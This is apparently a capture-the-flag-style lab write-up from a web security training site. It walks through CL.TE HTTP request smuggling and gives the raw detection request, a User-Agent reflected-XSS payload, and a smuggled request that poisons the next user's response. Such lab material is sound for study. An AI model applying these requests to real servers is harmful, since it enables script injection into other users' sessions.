# Lab: Exploiting HTTP request smuggling to deliver reflected XSS
>[!TIP] GOAL: Smuggle a GET request to the back-end server. Such request contains a XSS exploit that executes alert(1)

Details:
- The application is also vulnerable to reflected `XSS` via the `User-Agent` header.
- The next user's request to receive a response containing an `XSS` exploit that executes `alert(1)`.

## Steps
### Step 1. Detect what header the Front-end is using
![alt text](image.png)
```
POST / HTTP/1.1
Host: 0a9200c3036a2aa48249bb0300c70042.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked
\r\n
3\r\n
abc\r\n
X\r\n
```
> [!WARNING] As a result the request times out, therefore it is a strong indication of CL.TE

### Step 2. Find XSS vulnerability
Observe that `GET /post?postId=7` contains the `User-Agent` header which is reflected in the response.
![alt text](image-14.png)

That means that `User-Agent` header value can be set to contain a `<script>` like:
```html
User-Agent: a"/><script>alert(1)</script>
```
Which will be reflected in the response as:
```html
<input required type="hidden" name="userAgent" value="a"/><script>alert(1)</script>
```

### Step 3. Craft the CL.TE attack to smuggle an XSS exploit request for next user
```
POST / HTTP/1.1
Host: 0a490067034d61b98150489b00cd00ad.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 149
Transfer-Encoding: chunked
\r\n
0\r\n
\r\n
GET /post?postId=3 HTTP/1.1\r\n
User-Agent: a"/><script>alert(1)</script>\r\n
Content-Length: 7\r\n
Content-Type: application/x-www-form-urlencoded\r\n
\r\n
fo
```
- Front-end reads `Content-Length: 149`
- The Front-end sends the above chunk as it appears to the Back-end
- The Back-end reads `Transfer-Encoding: chunked`. It only interprets `0\r\n`, `\r\n` as part of the request content, the rest below is smuggled: 
```
GET /post?postId=3 HTTP/1.1\r\n
User-Agent: a"/><script>alert(1)</script>\r\n
Content-Length: 7\r\n
Content-Type: application/x-www-form-urlencoded\r\n
\r\n
fo
```
- The next user visiting `GET /post?postId=3` will get a poisoned header `User-Agent`
>[!WARNING] As a result the next user will get the alert(1)